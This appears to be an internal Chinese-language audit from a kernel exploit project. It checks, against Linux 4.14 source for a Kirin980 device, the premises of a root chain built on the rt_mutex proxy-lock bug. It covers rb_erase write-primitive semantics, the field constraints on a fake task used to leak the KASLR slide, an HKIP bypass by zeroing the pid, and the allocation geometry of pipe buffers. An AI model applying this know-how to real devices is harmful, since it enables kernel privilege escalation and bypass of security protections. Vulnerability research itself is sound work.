# 内核源码级复核（T1 / ksrc）

审查对象：`build/Code_Opensource/kernel/`（`Makefile:9-11` → 4.14.116，kirin980 `merge_kirin980_defconfig`）。
方法：只读 grep / read。未运行 QEMU、未连设备、未编译、未改任何文件（本文件除外）。
行号为本树行号，均已本地核对。

---

## 结论摘要

| # | 断言 | 结论 | 影响面 |
|---|---|---|---|
| 1 | `remove_waiter()` 清 `current->pi_blocked_on`，`rt_mutex_start_proxy_lock()` 失败路径（:1847）清错对象 | **成立** | 漏洞本体，exploit 全链前提 |
| 1b | `rt_mutex_adjust_prio_chain()` ownerless(`owner==0`) 在 `[9]` 早退 | **成立**，但只在 `requeue==true` 分支；`!requeue` 分支在 :641 有另一处早退 | 决定 `rt_mutex_dequeue` 会不会跑到 |
| 1c | `[10]/[11]` 会经 `rt_mutex_adjust_prio()` → `rt_mutex_setprio()` 写 `p->sched_class` | **成立** | slide 泄漏路线（`GL_SCHED_CAPTURE`） |
| 1d | 任务描述里的路径标记 `[3'][5][6][7][9][10][11]` 在本树存在 | **不成立（编号不存在）**：本树无 `[3']`；`[3]` 就是早退点；`[5]` 是 trylock 重试环 | 文档行号引用会误导 |
| 2 | `__rb_erase_augmented` 单子节点路径：主写 `*(T)=pc`，附带写 `*(parent+8/+0x10)=child`，无 `BUG_ON` | **成立**（但"必然附带写"只在 `parent != NULL`；`pc=0` 时写的是 `root->rb_node`） | 写原语语义与所有"副作用"结论 |
| 2b | `rb_leftmost` 为 NULL 时 `rt_mutex_top_waiter()` 的 `BUG_ON(w->lock != lock)` 会崩 | **成立**；且 `CONFIG_BUG` 下 `BUG_ON` 是 `brk`，本树 `rtmutex_common.h:69` 是唯一一处 | `PLAN §3.3` 的前提 |
| 3 | `alloc_pipe_info` 首次 `kcalloc(16,40)=640B` → kmalloc-1k；`F_SETPIPE_SZ(1MiB)` → `kcalloc(256,40)=10240B` → **kmalloc-16k order-3、2 对象** | **不成立**（`640B→kmalloc-1k` 成立；`10240B→kmalloc-16k slab` **不成立**：10240 > `KMALLOC_MAX_CACHE_SIZE`=8192 ⇒ `__kmalloc()` 走 `kmalloc_large()` ⇒ **order-2 的 16 KiB 整页 buddy 分配，不是任何 slab**；本内核最大 kmalloc cache 是 **kmalloc-8k**） | **S2 载体几何 + 全部下游守卫**（见 3a） |
| 3b | `pipe_write` merge 分支只需 `can_merge && offset+chars<=PAGE_SIZE`，`chars=total_len&4095` | **成立**（`nrbufs` 非 0 与 `chars!=0` 是前置条件） | 字节写 `gl_bytezero()` |
| 3c | `anon_pipe_buf_release` 在 `page_count(page)==1 && !tmp_page` 时**不** `put_page`，只缓存到 `tmp_page` | **部分不成立**：任务描述说"anon_pipe_buf_release 的 put_page"，实际是条件性 `put_page`；但这不削弱"别关 pipe"的结论（`free_pipe_info` 会 `__free_page(tmp_page)`） | 卫生纪律 |
| 4 | `hkip_check_uid_root()`：`pid==0` 走 `def_value=true` 直接放行；位图页由 `HKIP_HVC_ROWM_REGISTER` 注册 | **成立**（且本设备走 HVC 而非本地 dispatch 分支） | HKIP 绕过（pid 清零） |
| 4b | "HKIP 有两道 UID/GID 检查，两道都要置位" | **成立**（`hkip_check_xid_root()` 串联） | 位图路线 |
| 5 | `sysctl_bootid` 是 `static char[16]`，`random_table[5].data = &sysctl_bootid`，`maxlen=16`；读路径 `sprintf(buf,"%pU",uuid)` 读 16B | **成立**（另有 `if(!uuid[8]) generate_random_uuid()` 的**写**副作用） | boot_id oracle |
| 6 | `__slab_free`：`!new.inuse && n->nr_partial>=s->min_partial` 才 `discard_slab`；`put_cpu_partial` 的 `pobjects > s->cpu_partial` 才 drain；`__kmem_cache_shrink` 绕过 `min_partial` | **成立**（含一处重要补充：`was_frozen` 早退、以及 `unfreeze_partials` 里同样有 `min_partial` 门） | S2 回收 |
| 7 | `arch/arm64` 的 `virt_to_page/__virt_to_pgoff` 是编译期常量、KASLR 下仍成立 | **基本成立**：`PAGE_OFFSET`/`VMEMMAP_START` 都是纯编译期表达式，`virt_to_page()` 与 `pfn_to_page()` 代数上**恒等价**（`memstart_addr` 恒 `ARM64_MEMSTART_ALIGN`=`1<<30` 对齐，见 §7）。**唯一不成立的是归因**：`glstage.c:51-55` 说随机化来自 `CONFIG_RANDOMIZE_MEMORY`，arm64 无此选项；真实来源是 `CONFIG_RANDOMIZE_BASE` 的 `memstart_offset_seed`——但它只移动 `memstart_addr`，**不影响这两个常量** | `GL_BZ_PAGE_OFFSET/VMEMMAP` 其实**不需要**运行期获取（除非设备 `VA_BITS≠39`）；`glstage.c:51-55` 的注释理由要改 |
| 8 | `do_sys_poll` 只 `__put_user(fds[j].revents, &ufds->revents)`（偏移 6，2 字节） | **成立** | 回读通道（geom 校准） |
| 8b | `proc_mem_open` 的 `mmgrab()+mmput()` ⇒ 打开 `/proc/pid/mem` 会额外持一份 `mm_count` | **成立** | S2 回收失败的主因 |

**最重要的三条"不成立/需改注释"**：

0. **第 3 条（kmalloc-16k）是错的，而且它一路错在项目最核心的地方。**
   `kcalloc(256, sizeof(struct pipe_buffer)=40)` = 10240 B **不是 slab 分配**。
   `CONFIG_SLUB` 下 `KMALLOC_SHIFT_HIGH = PAGE_SHIFT + 1 = 13`、`KMALLOC_MAX_CACHE_SIZE = 8192`
   （`include/linux/slab.h:244,267`）；`__kmalloc()` 在调 `kmalloc_slab()` **之前**就
   `if (size > KMALLOC_MAX_CACHE_SIZE) { ret = kmalloc_large(size, flags); … return ret; }`
   （`mm/slub.c:4131-4136`）⇒ 10240 > 8192 ⇒ `alloc_pages(get_order(10240))` =
   **order-2（16 KiB）整页 buddy 分配**。本内核**根本没有 kmalloc-16k cache**：
   `kmalloc_caches[NR_KMALLOC_TYPES][KMALLOC_SHIFT_HIGH + 1]` 长度只有 14（下标 0..13，
   `mm/slab_common.c:934`），`create_kmalloc_caches()` 只在 `KMALLOC_SHIFT_LOW(3)..KMALLOC_SHIFT_HIGH(13)`
   上建 cache（`mm/slab_common.c:1106-1130`），`kmalloc_info[]` 里的 `kmalloc-16k/-32k/-64k` 名字
   从不注册。详见 3a 与「三、错误传播链」。
1. **`GL_BZ_PAGE_OFFSET / GL_BZ_VMEMMAP` 被写成"编译期 QEMU 值、设备需运行期获取"是对的；但 `glstage.c:51-55` 说设备随机化是因为 `CONFIG_RANDOMIZE_MEMORY`——本树 arm64 根本没有这个 Kconfig 选项**（`arch/arm64/Kconfig` 0 命中）。随机化来自 `CONFIG_RANDOMIZE_BASE` 的 `memstart_offset_seed`（`arch/arm64/kernel/kaslr.c:129` → `arch/arm64/mm/init.c:674-677`）。结论（必须运行期取）不变，理由要改。
2. **`GL_CARRIER_…/geom` 与文档多处把 `[3']` 当成源码里的标记；本树 `grep -n "3'" kernel/locking/rtmutex.c` = 0 命中。** `[3]` 才是"waiter 干净就早退"的那一步。

---

## 逐条详证

### 1. rtmutex：路径标记、ownerless 早退、remove_waiter 清错对象

#### 1a【成立】`remove_waiter()` 清的是 `current->pi_blocked_on`

`kernel/locking/rtmutex.c:1100-1112`：

```c
static void remove_waiter(struct rt_mutex *lock,
			  struct rt_mutex_waiter *waiter)
{
	bool is_top_waiter = (waiter == rt_mutex_top_waiter(lock));
	struct task_struct *owner = rt_mutex_owner(lock);
	struct rt_mutex *next_lock;

	lockdep_assert_held(&lock->wait_lock);

	raw_spin_lock(&current->pi_lock);
	rt_mutex_dequeue(lock, waiter);
	current->pi_blocked_on = NULL;      /* ← 清的是 current，不是 waiter->task */
	raw_spin_unlock(&current->pi_lock);
```

`remove_waiter()` 的全部调用者（`grep -n "remove_waiter(" kernel/locking/rtmutex.c`）：

```
1100:static void remove_waiter(struct rt_mutex *lock,
1308:			remove_waiter(lock, &waiter);      /* rt_mutex_slowlock, current == waiter->task */
1847:		remove_waiter(lock, waiter);               /* rt_mutex_start_proxy_lock ← CVE */
1953:		remove_waiter(lock, waiter);               /* rt_mutex_cleanup_proxy_lock, current == owner 候选 */
```

`kernel/locking/rtmutex.c:1838-1852`：

```c
int rt_mutex_start_proxy_lock(struct rt_mutex *lock,
			      struct rt_mutex_waiter *waiter,
			      struct task_struct *task)
{
	int ret;

	raw_spin_lock_irq(&lock->wait_lock);
	ret = __rt_mutex_start_proxy_lock(lock, waiter, task);
	if (unlikely(ret))
		remove_waiter(lock, waiter);          /* :1847 */
	raw_spin_unlock_irq(&lock->wait_lock);

	return ret;
}
```

`:1847` 处 `current` 是 `futex_requeue()` 的调用者（`FUTEX_CMP_REQUEUE_PI` 发起方），
`waiter->task` 是排在 `uaddr1` 上的被 requeue 任务（`kernel/futex.c:2264-2269` 传 `this->task`）。
两者不同 ⇒ 清错。**断言成立**，且与 `notes/EVIDENCE.md:22-32` 一致。

补充（对 exploit 有用的一条）：`:1845` 的 `__rt_mutex_start_proxy_lock()` 内部
`if (ret && !rt_mutex_owner(lock)) ret = 0;`（`rtmutex.c:1805-1815`）——
**只有当 lock 仍有 owner 时 `-EDEADLK` 才会冒到 `:1847`**。这正是 exploit 需要
"锁被别人占着"的原因。

#### 1b【成立，但描述需精确】ownerless 早退

`kernel/locking/rtmutex.c:718-728`：

```c
	if (!rt_mutex_owner(lock)) {
		/*
		 * If the requeue [7] above changed the top waiter,
		 * then we need to wake the new top waiter up to try
		 * to get the lock.
		 */
		if (prerequeue_top_waiter != rt_mutex_top_waiter(lock))
			wake_up_process(rt_mutex_top_waiter(lock)->task);
		raw_spin_unlock_irq(&lock->wait_lock);
		return 0;
	}
```

这段在 `[7] rt_mutex_dequeue(lock, waiter)`（`:681`）+ `rt_mutex_enqueue(lock, waiter)`（`:705`）
**之后**。所以"ownerless 让链早退"不等于"`rb_erase` 不会跑"——
`rb_erase_cached(&waiter->tree_entry)` 发生在 `:681`，**早于** `:718` 的早退。
`exploit/tools/rb_probe2.c:3-5` 说"ownerless 让链从 [11] 早退，所以 dequeue 不跑"是**错的**；
真正会跳过 `[7]` 的是 `requeue = false`：

`kernel/locking/rtmutex.c:586-591` 与 `:630-671`：

```c
	if (rt_mutex_waiter_equal(waiter, task_to_waiter(task))) {
		if (!detect_deadlock)
			goto out_unlock_pi;
		else
			requeue = false;
	}
	...
	if (!requeue) {
		/* No requeue[7] here. Just release @task [8] */
		raw_spin_unlock(&task->pi_lock);
		put_task_struct(task);
		if (!rt_mutex_owner(lock)) { ... return 0; }   /* :641-644 */
```

⇒ **有两条 ownerless 早退**：`:641`（`!requeue`，没有 dequeue）和 `:718`（`requeue`，dequeue 已跑）。
只有 `:641` 那条会跳掉 `rb_erase`。`notes/CURRENT-STATE.md:65-70` 的表述（"dequeue 之前无条件调用
`rt_mutex_top_waiter`"）成立：`:678` 的 `prerequeue_top_waiter = rt_mutex_top_waiter(lock);`
确实在 `:681` 之前且无条件（在 `requeue` 分支内）。

#### 1c【成立】`[10]/[11]` → `rt_mutex_setprio` → 写 `p->sched_class`

`kernel/locking/rtmutex.c:735-745`：

```c
	/* [11] requeue the pi waiters if necessary */
	if (waiter == rt_mutex_top_waiter(lock)) {
		rt_mutex_dequeue_pi(task, prerequeue_top_waiter);
		rt_mutex_enqueue_pi(task, waiter);
		rt_mutex_adjust_prio(task);
```

`kernel/locking/rtmutex.c:354-364`：

```c
static void rt_mutex_adjust_prio(struct task_struct *p)
{
	struct task_struct *pi_task = NULL;

	lockdep_assert_held(&p->pi_lock);

	if (task_has_pi_waiters(p))
		pi_task = task_top_pi_waiter(p)->task;

	rt_mutex_setprio(p, pi_task);
}
```

`kernel/sched/core.c:4696` + `:4795/4801/4807`：

```c
void rt_mutex_setprio(struct task_struct *p, struct task_struct *pi_task)
...
	} else if (rt_prio(prio)) {
		...
		p->sched_class = &rt_sched_class;      /* :4801 */
	} else {
		...
		p->sched_class = &fair_sched_class;    /* :4807 */
	}
```

⇒ 内核把静态符号地址写进 fake task 的 `sched_class` 字段。**断言成立**（`notes/CURRENT-STATE.md:139-143`）。

**但 exploit 需要额外满足 4 个早退条件**，这一条任务描述没写、`glstage.c` 也没在注释里点明：

- `kernel/sched/core.c:4713-4718`：`if (p->pi_top_task == pi_task && rt_mutex_mix_prio_equal(...)) return;`
  → fake task 的 `pi_top_task`（`+0x??`）必须不等于 `pi_task`，否则**直接返回，什么都不写**。
- `kernel/sched/core.c:4726-4730`：`if (unlikely(p == rq->idle)) { ... goto out_unlock; }`
  → fake task 必须**不是** `rq->idle`（`empty_zero_page` 全零页 fake task 不可能等于 idle，安全）。
- `kernel/sched/core.c:4727`：`WARN_ON(p->pi_blocked_on)` —— 仅 WARN，不是 panic
  （本树 `CONFIG_PANIC_ON_WARN` 未开；`config:?` 无该选项，`grep` 无命中）。
- `__task_rq_lock(p, &rf)`（`kernel/sched/core.c:312-332`）先做 `task_rq(p)`：
  `#define task_rq(p) cpu_rq(task_cpu(p))`（`kernel/sched/sched.h:1064`）、
  `task_cpu(p)` = `p->cpu`（`include/linux/sched.h:2232-2236`，`CONFIG_THREAD_INFO_IN_TASK=y`）。
  ⇒ **fake task 的 `cpu` 字段必须是一个合法的 CPU 号**，否则 `cpu_rq()` 越界。
  这是 `GL_SCHED_CAPTURE` 路线最容易被忽略的一条。

#### 1d【不成立】`[3']` 这个标记不存在

```
$ grep -n "3'" kernel/locking/rtmutex.c
(0 命中，rc=1)
```

本树 `rt_mutex_adjust_prio_chain()` 的注释标记是 `[1]..[13]`（`rtmutex.c:443-463`），无 `[3']`。
项目里 `work/diag/G1-EREC-SCAN-SAFETY.md:44,47`、`work/diag/GEOMETRY-DEVICE-2026-12-14.md:44,64`
都写 "[3'] 早退"，指的是 `:535-536`：

```c
	if (!waiter)
		goto out_unlock_pi;
```

以及 `:586` 的 `requeue = false` 之后 `!requeue` 分支。**建议全项目把 `[3']` 改写成
"`[3]`（`rtmutex.c:535/542/554/562/586` 五个早退条件的集合）"**，否则将来对照源码会找不到。

---

### 2. rb_erase：写入顺序、附带写条件、BUG_ON

#### 2a【成立】单子节点路径

`include/linux/rbtree_augmented.h:167-198`：

```c
	struct rb_node *child = node->rb_right;
	struct rb_node *tmp = node->rb_left;
	struct rb_node *parent, *rebalance;
	unsigned long pc;

	if (leftmost && node == *leftmost)
		*leftmost = rb_next(node);          /* ← 注意：也是一次写 */

	if (!tmp) {
		...
	} else if (!child) {
		/* Still case 1, but this time the child is node->rb_left */
		tmp->__rb_parent_color = pc = node->__rb_parent_color;   /* ← 主写 *(tmp)=pc */
		parent = __rb_parent(pc);                                /* pc & ~3 */
		__rb_change_child(node, tmp, parent, root);              /* ← 附带写 */
		rebalance = NULL;
		tmp = parent;
	}
```

`include/linux/rbtree_augmented.h:133-144`：

```c
static inline void
__rb_change_child(struct rb_node *old, struct rb_node *new,
		  struct rb_node *parent, struct rb_root *root)
{
	if (parent) {
		if (parent->rb_left == old)
			WRITE_ONCE(parent->rb_left, new);
		else
			WRITE_ONCE(parent->rb_right, new);
	} else
		WRITE_ONCE(root->rb_node, new);     /* ← pc==0 时落这里 */
}
```

结论（比 `notes/END-TO-END.md:75-84` 更精确）：

- **主写顺序**：先 `tmp->__rb_parent_color = pc`（写目标），再 `__rb_change_child`（写父）。
  `pc` 在赋值表达式里被同一句取出，所以**主写的值 == 附带写的父指针基址**，二者不可分离。
- **附带写不是"必然发生"，而是"必然发生一次，但目标二选一"**：
  `parent != NULL` → `*(parent+0x08)` 或 `*(parent+0x10)`（由 `parent->rb_left == old` 决定，
  **需要先读 `parent+0x10`**，所以 `parent` 必须可读）；
  `parent == NULL`（即 `pc & ~3 == 0`，也就是 `pc ∈ {0,1,2,3}`）→ `*(root->rb_node) = tmp`，
  写的是**假 lock 的 `waiters.rb_root.rb_node`**（`struct rb_root_cached` 首字段，
  见 `include/linux/rbtree.h:57-60`）。
  ⇒ 这正好解释了 `notes/EVIDENCE.md:640-661` 里 `pid=0` 那笔为什么失败：
  写 0 时附带写落在自己的假锁 `rb_root` 上，随后 `[7]` 的 `rt_mutex_enqueue()`
  （`rtmutex.c:296-309`）从 `rb_root.rb_node = T` 开始遍历，把 `T` 当 rb 节点解引用
  `T+0x08/T+0x10` ⇒ 崩。**该解释成立，且现在有了源码行的精确依据。**
- **`leftmost` 也是一写**：`:172-173`。当被删节点恰好是 `rb_leftmost` 时会写
  `*(假锁+0x10) = rb_next(node)`。`rb_next()` 会读 `node->rb_right`、再沿 `rb_parent` 上行
  （`lib/rbtree.c:528-557`）。所以想让"主写/附带写"之外**零额外写**，还需要
  `node != *leftmost`（或接受 `+0x10` 被写成 `rb_next` 的结果）。
  项目文档只提"主写 + 附带写"，**漏了 leftmost 这一笔**；`exploit/tools/rb_write.c:11-16`
  的注释同样只列两笔。

#### 2b【成立】`rb_erase_cached` 全链无 `BUG_ON`；`BUG_ON` 在 `rt_mutex_top_waiter`

```
$ grep -n "BUG\|WARN" lib/rbtree.c include/linux/rbtree_augmented.h
(0 命中，rc=1)
$ grep -n "BUG_ON" kernel/locking/rtmutex.c kernel/locking/rtmutex_common.h
kernel/locking/rtmutex_common.h:69:	BUG_ON(w->lock != lock);
```

`kernel/locking/rtmutex_common.h:62-71`：

```c
static inline struct rt_mutex_waiter *
rt_mutex_top_waiter(struct rt_mutex *lock)
{
	struct rt_mutex_waiter *w;

	w = rb_entry(lock->waiters.rb_leftmost,
		     struct rt_mutex_waiter, tree_entry);
	BUG_ON(w->lock != lock);

	return w;
}
```

`rb_entry` 的成员是 `tree_entry`（偏移 0，`rtmutex_common.h:27-28`），所以
`w = lock->waiters.rb_leftmost`；`rb_leftmost` 是 `rb_root_cached` 第二字段（`+0x10`），
`rt_mutex` 的 `waiters` 在 `+0x08`（`include/linux/rtmutex.h:30-33`）⇒ `w->lock` 在 `+0x38`。
`rb_leftmost == NULL` ⇒ 读地址 `0x38` ⇒ 缺页 oops。**`notes/EVIDENCE.md:960-968` 与
`notes/OPEN-PROBLEMS.md:257-260` 的结论成立。**

补充：本树 `CONFIG_BUG` 打开（`arch/arm64/Kconfig` 默认 y），`BUG_ON` 生成 `brk #0x800`，
与 `notes/SECURITY-IMPACT.md:71` 记的 `PC is at rt_mutex_adjust_prio_chain+0x4d8` 一致。

---

### 3. fs/pipe.c

#### 3a【一半成立 / 一半不成立】`alloc_pipe_info` 走 kmalloc-1k ✅；`F_SETPIPE_SZ(1MiB)` 走 kmalloc-16k ❌

**A. 首次 `kcalloc(16,40)=640B` → kmalloc-1k：【成立】**

`fs/pipe.c:646-676`：

```c
struct pipe_inode_info *alloc_pipe_info(void)
{
	...
	unsigned long pipe_bufs = PIPE_DEF_BUFFERS;      /* = 16, include/linux/pipe_fs_i.h:5 */
	...
	pipe = kzalloc(sizeof(struct pipe_inode_info), GFP_KERNEL_ACCOUNT);
	...
	pipe->bufs = kcalloc(pipe_bufs, sizeof(struct pipe_buffer),
			     GFP_KERNEL_ACCOUNT);
```

`sizeof(struct pipe_buffer)` = 40（`include/linux/pipe_fs_i.h:21-27`：`page`0/`offset`8/`len`0xc/`ops`0x10/`flags`0x18/`private`0x20）。
16×40 = 640B ≤ 8192 ⇒ 真的进 `kmalloc_slab(640)`：`mm/slab_common.c:980-996`，
`size>192` 走 `fls(size-1)` = `fls(639)` = 10 → `kmalloc_info[10] = {"kmalloc-1k", 1024}`
（`mm/slab_common.c:1010`）。**kmalloc-1k 成立。**

**B. `F_SETPIPE_SZ(1MiB)` 的 `kcalloc(256,40)=10240B` → kmalloc-16k：【不成立】**

`fs/pipe.c:1104-1117`（`pipe_set_size()`，即 `F_SETPIPE_SZ`）：

```c
	bufs = kcalloc(nr_pages, sizeof(*bufs),
		       GFP_KERNEL_ACCOUNT | __GFP_NOWARN);
```

`nr_pages = size >> PAGE_SHIFT`，`size = round_pipe_size(arg)`（`fs/pipe.c:1057-1072`，向上取 2 的幂）
⇒ `arg = 1MiB` ⇒ `nr_pages = 256` ⇒ `256×40 = 10240B`。**大小算对了，落点错了。**

关键在于 `__kmalloc()` 在调 `kmalloc_slab()` **之前**有一个提前返回。
`include/linux/slab.h:240-267`（`CONFIG_SLUB` 分支）：

```c
#ifdef CONFIG_SLUB
/*
 * SLUB directly allocates requests fitting in to an order-1 page
 * (PAGE_SIZE*2).  Larger requests are passed to the page allocator.
 */
#define KMALLOC_SHIFT_HIGH	(PAGE_SHIFT + 1)          /* = 12 + 1 = 13 */
#define KMALLOC_SHIFT_MAX	(MAX_ORDER + PAGE_SHIFT - 1)
#ifndef KMALLOC_SHIFT_LOW
#define KMALLOC_SHIFT_LOW	3
#endif
#endif
...
/* Maximum size for which we actually use a slab cache */
#define KMALLOC_MAX_CACHE_SIZE	(1UL << KMALLOC_SHIFT_HIGH)   /* = 1 << 13 = 8192 */
```

`mm/slub.c:4126-4138`：

```c
void *__kmalloc(size_t size, gfp_t flags)
{
	struct kmem_cache *s;
	void *ret;

	if (unlikely(size > KMALLOC_MAX_CACHE_SIZE)){
		ret = kmalloc_large(size, flags);       /* ← 10240 > 8192 走这里 */
		if (ret)
			page_tracker_set_type(virt_to_page(ret), TRACK_LSLAB, get_order(size));
		return ret;                             /* ← 提前返回，根本到不了 kmalloc_slab() */
	}

	s = kmalloc_slab(size, flags);
```

`include/linux/slab.h:466-471` + `mm/slab_common.c:1154-1175`：

```c
static __always_inline void *kmalloc_large(size_t size, gfp_t flags)
{
	unsigned int order = get_order(size);
	return kmalloc_order_trace(size, flags, order);
}
...
void *kmalloc_order(size_t size, gfp_t flags, unsigned int order)
{
	flags |= __GFP_COMP;
	page = alloc_pages(flags, order);        /* ← 直接向 buddy 要页 */
```

`get_order(10240)`：`include/asm-generic/getorder.h:47-52` 的常量分支
`ilog2((n)-1) - PAGE_SHIFT + 1` = `ilog2(10239) - 12 + 1` = `13 - 12 + 1` = **2**
⇒ **order-2 的 16 KiB 整页分配，来自 buddy 分配器，不属于任何 slab。**

**C. 本内核根本没有 kmalloc-16k 这个 cache（三条独立证据）**

1. `kmalloc_caches` 数组长度只有 14（下标 0..13）——`mm/slab_common.c:933-934`：

```c
struct kmem_cache *
kmalloc_caches[NR_KMALLOC_TYPES][KMALLOC_SHIFT_HIGH + 1] __ro_after_init;
```

   `KMALLOC_SHIFT_HIGH = 13` ⇒ 合法下标 `0..13`，最大 `2^13 = 8192`。index 14 是**越界**。

2. `kmalloc_slab()` 自己就写了"不该发生"的断言——`mm/slab_common.c:986-994`：

```c
	} else {
		if (unlikely(size > KMALLOC_MAX_CACHE_SIZE)) {
			WARN_ON(1);
			return NULL;
		}
		index = fls(size - 1);
	}
```

3. `create_kmalloc_caches()` 只在 `KMALLOC_SHIFT_LOW(3)..KMALLOC_SHIFT_HIGH(13)` 上建 cache
   ——`mm/slab_common.c:1106-1130`：

```c
	for (type = KMALLOC_NORMAL; type <= KMALLOC_RECLAIM; type++) {
		for (i = KMALLOC_SHIFT_LOW; i <= KMALLOC_SHIFT_HIGH; i++) {
			if (!kmalloc_caches[type][i])
				new_kmalloc_cache(i, type, flags);
```

   ⇒ 最大注册到 `2^13 = kmalloc-8k`。`kmalloc_info[]`（`mm/slab_common.c:1004-1019`）里
   `{"kmalloc-16k", 16384}`（`:1012`）、`kmalloc-32k/-64k` 这些**名字**只是给
   `slub_debug=,kmalloc-xx` 解析用的表项（见 `:999-1003` 的注释），**从不被注册成 cache**。

我原文用的 `fls(10239) = 14 → index 14 → 2^14 = kmalloc-16k` 正是 `kmalloc_slab()` 里
`:993` 那一行——但那一行**只在 `size <= KMALLOC_MAX_CACHE_SIZE` 时才被走到**。
把 `kmalloc_info[14]` 的名字当成"真的存在一个 kmalloc-16k cache"，是这条链一路错下去的根源。

**D. 实测旁证（guest `/proc/slabinfo`）**

`work/logs/diag-slabgeom.log:996-999`：guest 里最大的 kmalloc cache 就是 kmalloc-8k，
且没有 kmalloc-16k 行——

```
[geom] mm_struct      objsize=896 objs/slab=36 pages/slab=8 -> order=3 slots=36 active=72
[geom] kmalloc-8k     objsize=8192 objs/slab=4 pages/slab=8 -> order=3 slots=4 active=24
[geom] kmalloc-4k     objsize=4096 objs/slab=8 pages/slab=8 -> order=3 slots=8 active=104
[geom] kmalloc-2k     objsize=2048 objs/slab=16 pages/slab=8 -> order=3 slots=16 active=176
[geom] kmalloc-1k     objsize=1024 objs/slab=32 pages/slab=8 -> order=3 slots=32 active=544
```

```
$ grep -c "kmalloc-16k" work/logs/diag-slabgeom.log
0
$ grep -o "kmalloc-[0-9]*k" work/logs/diag-slabgeom.log | sort -u | tail -4
kmalloc-1k
kmalloc-2k
kmalloc-4k
kmalloc-8k
```

⇒ **kmalloc-16k 这一行在 guest 里根本不存在。**

**E. 顺带纠正：`kmalloc-16k` 的 order 推导本身也不适用**

我原文这段（`calculate_order()` + `slub_max_order = PAGE_ALLOC_COSTLY_ORDER` ⇒ order-3、2 对象）
推导的是"**如果**存在一个 16384 字节的 slab cache，它的 order 会是多少"——这个推导对
`slub_debug` 那种场景没错，但**对一个从不存在的 cache 没有意义**。
真实发生的 order 是 `get_order(10240) = 2`，由 buddy 决定，**与 `calculate_order()` 无关**。
（`order-2` 的 16 KiB 块切成两个 8 KiB 半块，**不是** order-3 的 32 KiB 切成两个 16 KiB 半块——
这一点直接影响 S2 的候选地址与"两个半块"的语义，见下面「三、错误传播链」。）

**F. 关于 `GFP_KERNEL_ACCOUNT` 的那条 ⚠️ 作废**

我原文担心 `memcg_kmem_enabled()` 会把分配导向 per-memcg 子 cache。
既然 10240B 根本不进 slab（走 `kmalloc_large()`→`alloc_pages()`，`memcg_kmem_get_cache()`
只在 `slab_alloc` 路径上被调用，见 `mm/slab.h:447-451`），**这条对 S2 不成立**。
`__GFP_ACCOUNT` 在页分配器里影响的是 memcg 记账，不影响页的物理来源。

---

#### 三、错误传播链：一个"不存在的 cache"如何打掉整条设备链

这一节回答 lead 的问题："为什么第 3 条是整份任务里最关键的一条"。

#### 3.1 错在哪一步

不是"算错了某个数字"，而是**把一个只用于调试参数解析的名字表（`kmalloc_info[]`）
当成了真实存在的 cache 列表**。由此产生三个连锁错误：

| 错误认知 | 真实情况 |
|---|---|
| 10240B 落 kmalloc-16k slab | 10240B > 8192 上限 → `kmalloc_large()` → **order-2 整页** |
| 这个 slab 是 **order-3**（32 KiB，2 个 16 KiB 对象） | 实际是 **order-2**（16 KiB，**1** 个对象，本身就是一个整块） |
| S2 的候选是"一个 32 KiB order-3 块被切成两个 16 KiB 半块"（`S2`、`S2+0x4000`） | order-2 只有 **16 KiB**；所谓"两个半块 `S2`/`S2+0x4000`"是**两个相邻的 order-2 块**，不是同一块的上下半 |

第三条最要命：**`g_s2_cand[1] = g_s2_cand[0] + 0x4000` 这个"同块上下半"假设，
在 order-2 语义下没有依据**。两个连续 order-2 块来自 buddy，是否物理相邻、
以及 pipe 的 bufs 落在哪个块，都**没有"同一 order-3 块的两半"那种约束**。
（这不代表代码当前一定错——它还依赖后续 redirect+readback 自证——但**推理前提是错的**。）

#### 3.2 下游：守卫第一次是"恒假"，改后变成"恒真但无证明力"

**改前（`s2v-r12.log`、`s2v-r13.log`）**——用"新建了多少个 kmalloc-16k slab"当守卫：

- 读 `/sys/kernel/slab/kmalloc-16k/slabs`，但该 cache **不存在** ⇒ 读失败 ⇒ 计数恒 `-1`。
- `s2v-r13.log:1154`：预热阶段就打印 `kmalloc-16k slabs=-1`。
- `s2v-r13.log:1280`：

```
[s2] acquired S2=0xffffffd397880000 candidates=0xffffffd397880000/0xffffffd397884000 pg=... newslabs=-1
[s2] S2-GUARD-FAIL: resize created no kmalloc-16k slab (newslabs=-1) -> no redirect writes
[s2] S2 unavailable: refusing the pid=0/credential chain and parking (fail closed)
```

- ⇒ **`S2-VERIFY-OK` 在这 14 份日志里出现 0 次**（`grep -h "S2-VERIFY-OK" work/logs/s2v-*.log | wc -l` = **0**），
  这是"恒 fail-closed"的直接证据。

**改后（当前工作区 `ghostlock.c`，`git status` 显示 ` M`，mtime 19:24）**——
守卫换成"`resized > 0 && delivered >= 2`，placement 由 redirect+readback 自证"，
且注释已正确写出 `KMALLOC_SHIFT_HIGH=13 / kmalloc_large / order-2`（`ghostlock.c:218-238, 420-433, 578-587`）。
即**我第 3 条的这个源码错误已经被 lead 在代码里修掉了**。

但**链路仍未打通**：`s2v-r16.log`（20:01，新路径）依然

```
[s2] S2-PIPES-ARMED resized=64/64 (order-2 pipe bufs; there is no kmalloc-16k cache: KMALLOC_SHIFT_HIGH=13)
[s2] acquired S2=0xffffffd216c18000 candidates=0xffffffd216c18000/0xffffffd216c1c000 ...
[s2] VERDICT: S2-VERIFY-FAIL (no pipe bufs at either candidate; byte-write backend stays disarmed)
```

`S2-VERIFY-FAIL` 也在 `r4/r5/r6/r8/r10` 出现过。⇒ **"order-2 改对了"只是去掉了人为的
恒假守卫；S2 命中率本身仍是 0/N。**

#### 3.3 对 `gl_bytezero` 的连带影响

`gl_bytezero_init()` 只在 `s2_verify_and_arm()` 成功后被调用（`ghostlock.c:4513`
`if (s2_verify_and_arm(hwfd) != 0)`）。S2 从不 verify-OK ⇒ **字节写后端从不 arm** ⇒
设备目标的 `GL_HKIP_PID_ZERO` 必然打到"不可用"分支并 park。
这条因果**成立**，但请注意它现在的成因是 **S2 命中失败**，而不再是旧版的"cache 不存在导致守卫恒假"
（后者已在代码里修掉）。

#### 3.4 文档侧：源头的两处错误结论必须撤回

| 位置 | 原文 | 应改成 |
|---|---|---|
| `notes/BPF-READBACK.md:44` | "10240 → kmalloc-16k（order-3，**2** 对象）" | **错**。10240 > `KMALLOC_MAX_CACHE_SIZE`(8192) ⇒ `kmalloc_large()` ⇒ **order-2，1 个 16 KiB 整页** |
| `notes/BPF-READBACK.md:69` | "落 kmalloc-16k = order-3 slab、2 个 16 KiB 对象（`S+0` 与 `S+0x4000`）" | **错**，同上；且"同一 order-3 块的两半"这个几何前提不成立 |
